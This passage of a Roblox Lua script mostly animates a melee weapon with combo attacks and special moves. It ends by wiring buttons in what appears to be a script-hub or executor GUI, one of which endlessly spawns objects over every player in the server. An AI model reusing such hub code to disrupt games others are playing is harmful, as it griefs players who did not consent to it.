		con1=Hitbox.Touched:connect(function(hit) Damagefunc(Hitbox,hit,10,30,math.random(10,20),"Normal",RootPart,.2,1) end) 
		for i=0,1,0.1 do
			swait()
			RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(10),math.rad(0),math.rad(80)),.3)
			Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(-5),math.rad(10),math.rad(-70)),.3)
			RW.C0 = clerp(RW.C0, CFrame.new(1.5, 0.5, 0) * angles(math.rad(0), math.rad(90), math.rad(90)), 0.3)
			LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(80), math.rad(-70), math.rad(0)), 0.3)
			RH.C0=clerp(RH.C0,cf(1,-1,0.2)*angles(math.rad(0),math.rad(40),math.rad(20)),.3)
			LH.C0=clerp(LH.C0,cf(-1,-1,0)*angles(math.rad(0),math.rad(-60),math.rad(0)),.3)
			Handleweld.C0=clerp(Handleweld.C0,cf(0,0,0)*angles(math.rad(0),math.rad(-5),math.rad(0)),.3)
		end
		so("http://roblox.com/asset/?id=92597369",Hitbox,1,0.6) 
		so("http://roblox.com/asset/?id=231917871",Hitbox,1,0.8) 
		for i=0,1,0.1 do
			swait()
			local blcf = Hitbox.CFrame*CFrame.new(0,.5,0)
			if scfr and (Hitbox.Position-scfr.p).magnitude > .1 then
				local h = 5
				local a,b = Triangle((scfr*CFrame.new(0,h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p,(blcf*CFrame.new(0,h/2,0)).p)
				if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
				local a,b = Triangle((blcf*CFrame.new(0,h/2,0)).p,(blcf*CFrame.new(0,-h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p)
				if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
				scfr = blcf
			elseif not scfr then
				scfr = blcf
			end
			RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(10),math.rad(0),math.rad(-80)),.3)
			Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(-5),math.rad(5),math.rad(70)),.3)
			RW.C0 = clerp(RW.C0, CFrame.new(1.5, 0.5, 0.5) * angles(math.rad(0), math.rad(-70), math.rad(90)), 0.3)
			LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(70), math.rad(-70), math.rad(0)), 0.3)
			RH.C0=clerp(RH.C0,cf(1,-1,0.2)*angles(math.rad(0),math.rad(40),math.rad(20)),.3)
			LH.C0=clerp(LH.C0,cf(-1,-1,0)*angles(math.rad(0),math.rad(-60),math.rad(0)),.3)
			Handleweld.C0=clerp(Handleweld.C0,cf(0,0,0)*angles(math.rad(0),math.rad(-5),math.rad(0)),.3)
		end
		attack=false
		con1:disconnect()
		scfr = nil
	end

	function attacktwo()
		attack=true
		con1=Hitbox.Touched:connect(function(hit) Damagefunc(Hitbox,hit,10,30,math.random(10,20),"Normal",RootPart,.2,1) end) 
		for i=0,1,0.1 do
			swait()
			RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(10),math.rad(0),math.rad(90)),.2)
			Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(5),math.rad(-5),math.rad(-80)),.3)
			RW.C0=clerp(RW.C0,cf(1.5,0.5,0)*euler(math.rad(0),math.rad(90),math.rad(90)),.1)
			LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(70), math.rad(-70), math.rad(0)), 0.3)

		end

		for i=0,1,1 do
			swait()
			so("http://roblox.com/asset/?id=92597369",Hitbox,1,0.7) 
			so("http://www.roblox.com/asset/?id=234365573",Hitbox,1,0.7)
			for i=0,1,0.1 do
				swait()
				local blcf = Hitbox.CFrame*CFrame.new(0,.5,0)
				if scfr and (Hitbox.Position-scfr.p).magnitude > .1 then
					local h = 5
					local a,b = Triangle((scfr*CFrame.new(0,h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p,(blcf*CFrame.new(0,h/2,0)).p)
					if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
					local a,b = Triangle((blcf*CFrame.new(0,h/2,0)).p,(blcf*CFrame.new(0,-h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p)
					if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
					scfr = blcf
				elseif not scfr then
					scfr = blcf
				end
				RootJoint.C0=clerp(RootJoint.C0,RootCF*cf(0,0,0)*euler(0,0,-6*i),.3)
				Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(5),math.rad(-5),math.rad(-50)),.3)
				RW.C0=clerp(RW.C0,cf(1.5,0.5,0)*euler(math.rad(0),math.rad(-10),math.rad(90)),.1)
				LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(0), math.rad(0), math.rad(-60)), 0.3)
				Handleweld.C0=clerp(Handleweld.C0,cf(0,-0,0)*angles(math.rad(-50),math.rad(0),math.rad(0)),.3)
			end
		end
		con1:disconnect()
		attack=false
		scfr = nil
	end

	function attackthree()
		attack=true
		con1=Hitbox.Touched:connect(function(hit) Damagefunc(Hitbox,hit,10,30,math.random(10,20),"Normal",RootPart,.2,1) end) 
		for i=0,1,0.1 do
			swait()
			RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(-10),math.rad(0),math.rad(00)),.3)
			Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(5),math.rad(-5),math.rad(00)),.3)
			RW.C0=clerp(RW.C0,cf(1,0.8,-1)*angles(math.rad(150),math.rad(0),math.rad(-50)),.3)
			LW.C0=clerp(LW.C0,cf(-1,0.8,-1)*angles(math.rad(150),math.rad(0),math.rad(50)),.3)
			RH.C0=clerp(RH.C0,cf(1,-1,.2)*angles(math.rad(0),math.rad(90),math.rad(0)),.3)
			LH.C0=clerp(LH.C0,cf(-1,-1,-.2)*angles(math.rad(0),math.rad(-90),math.rad(0)),.3)
			Handleweld.C0=clerp(Handleweld.C0,cf(-1,0,-.2)*angles(math.rad(-20),math.rad(-20),math.rad(50)),.3)
		end
		so("http://roblox.com/asset/?id=92597369",Hitbox,1,0.4) 
		so("http://www.roblox.com/asset/?id=234365549",Hitbox,1,0.6)
		for i=0,1,.1 do
			swait()
			local blcf = Hitbox.CFrame*CFrame.new(0,.5,0)
			if scfr and (Hitbox.Position-scfr.p).magnitude > .1 then
				local h = 5
				local a,b = Triangle((scfr*CFrame.new(0,h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p,(blcf*CFrame.new(0,h/2,0)).p)
				if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
				local a,b = Triangle((blcf*CFrame.new(0,h/2,0)).p,(blcf*CFrame.new(0,-h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p)
				if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
				scfr = blcf
			elseif not scfr then
				scfr = blcf
			end
			RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(20),math.rad(0),math.rad(0)),.3)
			Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(-10),math.rad(-5),math.rad(00)),.3)
			RW.C0=clerp(RW.C0,cf(1,0.2,-.5)*angles(math.rad(10),math.rad(0),math.rad(-50)),.3)
			LW.C0=clerp(LW.C0,cf(-1,0.2,-.5)*angles(math.rad(10),math.rad(0),math.rad(50)),.3)
			RH.C0=clerp(RH.C0,cf(1,-1,.2)*angles(math.rad(0),math.rad(90),math.rad(0)),.3)
			LH.C0=clerp(LH.C0,cf(-1,-1,-.2)*angles(math.rad(0),math.rad(-90),math.rad(0)),.3)
			Handleweld.C0=clerp(Handleweld.C0,cf(-1,0,-.2)*angles(math.rad(-20),math.rad(-20),math.rad(50)),.3)
		end
		attack=false
		con1:disconnect()
		scfr = nil
	end

	function CyanMoon()
		attack=true
		con1=Hitbox.Touched:connect(function(hit) Damagefunc(Hitbox,hit,10,30,math.random(10,20),"Normal",RootPart,.2,1) end) 
		for i=0,1,0.1 do
			swait()
			RW.C0=clerp(RW.C0,cf(1.5,0.5,0)*angles(math.rad(0),math.rad(120),math.rad(80)),.3)
			LW.C0=clerp(LW.C0,cf(-1.5,0.5,0)*angles(math.rad(-10),math.rad(0),math.rad(-10)),.3)
			Handleweld.C0=clerp(Handleweld.C0,cf(0,0,0)*angles(math.rad(-30),math.rad(-5),math.rad(0)),.3)
		end
		for i=1,4 do
			so("http://roblox.com/asset/?id=92597369",Hitbox,1,0.5) 
			so("http://roblox.com/asset/?id=28144425",Torso,1,0.8)
			swait()
			for i=0,1,0.1 do
				swait()
				local blcf = Hitbox.CFrame*CFrame.new(0,.5,0)
				if scfr and (Hitbox.Position-scfr.p).magnitude > .1 then
					local h = 5
					local a,b = Triangle((scfr*CFrame.new(0,h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p,(blcf*CFrame.new(0,h/2,0)).p)
					if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
					local a,b = Triangle((blcf*CFrame.new(0,h/2,0)).p,(blcf*CFrame.new(0,-h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p)
					if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
					scfr = blcf
				elseif not scfr then
					scfr = blcf
				end
				RW.C0=clerp(RW.C0,cf(1.5,0.5,0)*angles(math.rad(0),math.rad(-40),math.rad(90)),.3)
				LW.C0=clerp(LW.C0,cf(-1.5,0.5,0)*angles(math.rad(-20),math.rad(0),math.rad(-60)),.3)
				RootJoint.C0=clerp(RootJoint.C0,RootCF*cf(0,0,5)*euler(0,-1.5,-6*i),.3)
				Handleweld.C0=clerp(Handleweld.C0,cf(0,0,0)*angles(math.rad(-30),math.rad(-5),math.rad(0)),.3)
			end
		end
		attack=false
		con1:disconnect()
		scfr = nil
	end

	function BreakEffect(brickcolor,cframe,x1,y1,z1)
		local prt=part("Custom",workspace,"SmoothPlastic",0,0,"Really red","Effect",vt(0.5,0.5,0.5))
		prt.Anchored=true
		prt.CFrame=cframe*euler(math.random(-50,50),math.random(-50,50),math.random(-50,50))
		local msh=mesh("SpecialMesh",prt,"Sphere","",vt(0,0,0),vt(x1,y1,z1))
		coroutine.resume(coroutine.create(function(Part,CF,Numbb,randnumb) 
			CF=Part.CFrame
			Numbb=0
			randnumb=math.random()-math.random()
			for i=0,1,0.05 do
				wait()
				CF=CF*cf(0,1,0)
				--Part.CFrame=Part.CFrame*euler(0.5,0,0)*cf(0,1,0)
				Part.CFrame=CF*euler(Numbb,0,0)
				Part.Transparency=i
				Numbb=Numbb+randnumb
			end
			Part.Parent=nil
		end),prt)
	end

	function Execution() --HEUAHUEHAUEHAUHUEAHUAEHUAHEUAHEUH
		attack=true
		con1=Hitbox.Touched:connect(function(hit) Damagefunc(Hitbox,hit,90,100,math.random(10,20),"Knockdown",RootPart,.2,1) end) 
		for i=0,1,0.03 do
			swait()
			RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(0),math.rad(0),math.rad(60)),.1)
			Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(5),math.rad(0),math.rad(-60)),.1)
			RW.C0=clerp(RW.C0,cf(1.5,0.5,0)*euler(math.rad(0),math.rad(90),math.rad(120)),.1)
			LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(100), math.rad(0), math.rad(0)), 0.1)
			RH.C0=clerp(RH.C0,cf(1,-1,0)*angles(math.rad(0),math.rad(90),math.rad(-10)),.1)
			LH.C0=clerp(LH.C0,cf(-1,-1,0)*angles(math.rad(0),math.rad(-90),math.rad(0)),.2)
			Handleweld.C0=clerp(Handleweld.C0,cf(0,-0,.4)*angles(math.rad(0),math.rad(10),math.rad(0)),.1)
		end
		so("http://roblox.com/asset/?id=92597369",Hitbox,1,0.5) 
		so("http://roblox.com/asset/?id=28144425",Torso,1,0.5)
		hitconasdf = Hitbox.Touched:connect(function(hit)
			local hum12 = hit.Parent:FindFirstChild("Humanoid")
			if hum12 and not hum12:IsDescendantOf(Character) then
				so('http://roblox.com/asset/?id=154965973',Hitbox,1,0.8)
				for i = 1,20 do
					BreakEffect(BrickColor.new("Really red"),hit.Parent.Torso.CFrame,0.5,math.random(5,20),0.5)
				end
				hitconasdf:disconnect()
			end
		end)
		for i=0,1,0.03 do
			swait()
			local blcf = Hitbox.CFrame*CFrame.new(0,.5,0)
			if scfr and (Hitbox.Position-scfr.p).magnitude > .1 then
				local h = 5
				local a,b = Triangle((scfr*CFrame.new(0,h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p,(blcf*CFrame.new(0,h/2,0)).p)
				if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
				local a,b = Triangle((blcf*CFrame.new(0,h/2,0)).p,(blcf*CFrame.new(0,-h/2,0)).p,(scfr*CFrame.new(0,-h/2,0)).p)
				if a then game.Debris:AddItem(a,1) end if b then game.Debris:AddItem(b,1) end
				scfr = blcf
			elseif not scfr then
				scfr = blcf
			end
			RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(0),math.rad(0),math.rad(-90)),.2)
			Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(5),math.rad(0),math.rad(60)),.2)
			RW.C0=clerp(RW.C0,cf(1.5,0.5,0)*euler(math.rad(0),math.rad(-20),math.rad(70)),.2)
			LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(0), math.rad(0), math.rad(-40)), 0.2)
			RH.C0=clerp(RH.C0,cf(1,-1,0)*angles(math.rad(0),math.rad(90),math.rad(-10)),.2)
			LH.C0=clerp(LH.C0,cf(-1,-1,0)*angles(math.rad(0),math.rad(-90),math.rad(0)),.2)
			Handleweld.C0=clerp(Handleweld.C0,cf(0,-0,.4)*angles(math.rad(0),math.rad(10),math.rad(0)),.2)
		end
		attack=false
		con1:disconnect()
		scfr = nil
		pcall(function()
			hitconasdf:disconnect()
		end)
	end

	mouse.Button1Down:connect(function()
		if attack==false then
			if attacktype==1 then
				attack=true
				attacktype=2
				attackone()
			elseif attacktype==2 then
				attack=true
				attacktype=3
				attacktwo()
			elseif attacktype==3 then
				attack=true
				attacktype=1
				attackthree()
			end
		end
	end)

	mouse.KeyDown:connect(function(k)
		k=k:lower()
		if k=='q' then
			if attack==false then
				CyanMoon()
			end
		elseif k=='e' then
			if attack==false then
				Execution()
			end
		end
	end)


	local sine = 0
	local change = 1
	local val = 0

	while true do
		swait()
		sine = sine + change
		local torvel=(RootPart.Velocity*Vector3.new(1,0,1)).magnitude 
		local velderp=RootPart.Velocity.y
		hitfloor,posfloor=rayCast(RootPart.Position,(CFrame.new(RootPart.Position,RootPart.Position - Vector3.new(0,1,0))).lookVector,4,Character)
		if equipped==true or equipped==false then
			if attack==false then
				idle=idle+1
			else
				idle=0
			end
			if idle>=500 then
				if attack==false then
					--Sheath()
				end
			end
			if RootPart.Velocity.y > 1 and hitfloor==nil then 
				Anim="Jump"
				if attack==false then
					RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(-5),math.rad(0),math.rad(0)),.3)
					Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(-10),math.rad(0),math.rad(0)),.3)
					RW.C0 = clerp(RW.C0, CFrame.new(1.5, 0.5, 0) * angles(math.rad(30), math.rad(0), math.rad(10)), 0.3)
					LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(-20), math.rad(0), math.rad(-30)), 0.3)
					RH.C0=clerp(RH.C0,cf(1,-1,0)*angles(math.rad(0),math.rad(90),math.rad(-20)),.3)
					LH.C0=clerp(LH.C0,cf(-1,-1,0)*angles(math.rad(0),math.rad(-60),math.rad(0)),.3)
					Handleweld.C0=clerp(Handleweld.C0,cf(0,-0,.4)*angles(math.rad(85),math.rad(10),math.rad(0)),.3)
				end
			elseif RootPart.Velocity.y < -1 and hitfloor==nil then 
				Anim="Fall"
				if attack==false then
					RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(5),math.rad(0),math.rad(0)),.3)
					Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(10),math.rad(0),math.rad(0)),.3)
					RW.C0 = clerp(RW.C0, CFrame.new(1.5, 0.5, 0) * angles(math.rad(30), math.rad(0), math.rad(20)), 0.3)
					LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(-20), math.rad(0), math.rad(-40)), 0.3)
					RH.C0=clerp(RH.C0,cf(1,-1,0)*angles(math.rad(0),math.rad(90),math.rad(-20)),.3)
					LH.C0=clerp(LH.C0,cf(-1,-1,0)*angles(math.rad(0),math.rad(-60),math.rad(0)),.3)
					Handleweld.C0=clerp(Handleweld.C0,cf(0,-0,.4)*angles(math.rad(85),math.rad(10),math.rad(0)),.3)
				end
			elseif torvel<1 and hitfloor~=nil then
				Anim="Idle"
				if attack==false then
					RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(10),math.rad(0),math.rad(60)),.3)
					Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(-5),math.rad(5),math.rad(-50)),.3)
					RW.C0 = clerp(RW.C0, CFrame.new(1.5, 0.5, 0) * angles(math.rad(70), math.rad(100), math.rad(0)), 0.3)
					LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(50), math.rad(-70), math.rad(0)), 0.3)
					RH.C0=clerp(RH.C0,cf(1,-1,0.2)*angles(math.rad(0),math.rad(40),math.rad(20)),.3)
					LH.C0=clerp(LH.C0,cf(-1,-1,0)*angles(math.rad(0),math.rad(-60),math.rad(0)),.3)
					Handleweld.C0=clerp(Handleweld.C0,cf(0,0,0)*angles(math.rad(0),math.rad(-5),math.rad(0)),.3)
				end
			elseif torvel>2 and hitfloor~=nil then
				Anim="Walk"
				if attack==false then
					change=3
					RootJoint.C0 = clerp(RootJoint.C0,RootCF*cf(0,0,0)* angles(math.rad(20),math.rad(0),math.rad(60)),.3)
					Torso.Neck.C0 = clerp(Torso.Neck.C0,necko *angles(math.rad(-10),math.rad(10),math.rad(-50)),.3)
					RW.C0 = clerp(RW.C0, CFrame.new(1.5, 0.5, 0) * angles(math.rad(70), math.rad(100), math.rad(0)), 0.3)
					LW.C0 = clerp(LW.C0, CFrame.new(-1.5, 0.5, 0) * angles(math.rad(50), math.rad(-70), math.rad(0)), 0.3)
					RH.C0=clerp(RH.C0,cf(1,-1,0)*angles(math.rad(0),math.rad(80),math.rad(20)),.3)
					LH.C0=clerp(LH.C0,cf(-1,-1,0)*angles(math.rad(0),math.rad(-100),math.rad(0)),.3)
					Handleweld.C0=clerp(Handleweld.C0,cf(0,0,0)*angles(math.rad(0),math.rad(-5),math.rad(0)),.3)
				end
			end
		end
		if #Effects>0 then
			for e=1,#Effects do
				if Effects[e]~=nil then
					local Thing=Effects[e]
					if Thing~=nil then
						local Part=Thing[1]
						local Mode=Thing[2]
						local Delay=Thing[3]
						local IncX=Thing[4]
						local IncY=Thing[5]
						local IncZ=Thing[6]
						if Thing[1].Transparency<=1 then
							if Thing[2]=="Block1" then
								Thing[1].CFrame=Thing[1].CFrame*euler(math.random(-50,50),math.random(-50,50),math.random(-50,50))
								Mesh=Thing[1].Mesh
								Mesh.Scale=Mesh.Scale+vt(Thing[4],Thing[5],Thing[6])
								Thing[1].Transparency=Thing[1].Transparency+Thing[3]
							elseif Thing[2]=="Cylinder" then
								Mesh=Thing[1].Mesh
								Mesh.Scale=Mesh.Scale+vt(Thing[4],Thing[5],Thing[6])
								Thing[1].Transparency=Thing[1].Transparency+Thing[3]
							elseif Thing[2]=="Blood" then
								Mesh=Thing[7]
								Thing[1].CFrame=Thing[1].CFrame*cf(0,.5,0)
								Mesh.Scale=Mesh.Scale+vt(Thing[4],Thing[5],Thing[6])
								Thing[1].Transparency=Thing[1].Transparency+Thing[3]
							elseif Thing[2]=="Elec" then
								Mesh=Thing[1].Mesh
								Mesh.Scale=Mesh.Scale+vt(Thing[7],Thing[8],Thing[9])
								Thing[1].Transparency=Thing[1].Transparency+Thing[3]
							elseif Thing[2]=="Disappear" then
								Thing[1].Transparency=Thing[1].Transparency+Thing[3]
							end
						else
							Part.Parent=nil
							table.remove(Effects,e)
						end
					end
				end
			end
		end
	end
end)

end)

TextButton27 = Frame1:GetChildren()[23]
Script28 = TextButton27:FindFirstChild("Script")
task.spawn(function()
    local script = Script28
script.Parent.MouseButton1Click:connect(function()
	while true do
		wait(5)
		for i,v in pairs(game.Players:GetChildren()) do
			pcall(function ()
				local taco = Instance.new("Part", game.Workspace)
				taco.CanCollide = true
				local m = Instance.new("SpecialMesh",taco)
				m.MeshId = "http://www.roblox.com/asset/?id=14846869"
				m.TextureId = "http://www.roblox.com/asset/?id=14846834"
				taco.CFrame = v.Character.Head.CFrame + Vector3.new(math.random(-50,50),100,math.random(-50,50))
			end)
		end
	end
end)


end)

TextButton28 = Gui:GetChildren()[3]
LocalScript22 = TextButton28:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript22
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.Parent.Exe.Visible = true
	script.Parent.Parent.Credits.Visible = false
end)

end)

TextButton29 = Gui:GetChildren()[4]
LocalScript23 = TextButton29:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript23
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.Parent.Exe.Visible = false
	script.Parent.Parent.Credits.Visible =  true
end)

end)

LocalScript24 = min:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript24
local gui = script.Parent.Parent.Gui

script.Parent.MouseButton1Click:Connect(function()
	gui.Visible = not gui.Visible
end)

end)

LocalScript25 = close:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript25
local drag = script.Parent.Parent.drag

script.Parent.MouseButton1Click:Connect(function()
	drag.Visible = false
end)

end)

Icon = ScreenGui:FindFirstChild("Icon")
ImageLabel = Icon:FindFirstChild("ImageLabel")
LocalScript26 = ImageLabel:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript26
local path = script.Parent

while true do
	wait()
	path.Rotation = path.Rotation +3.4
end

end)

Script29 = ScreenGui:GetChildren()[4]
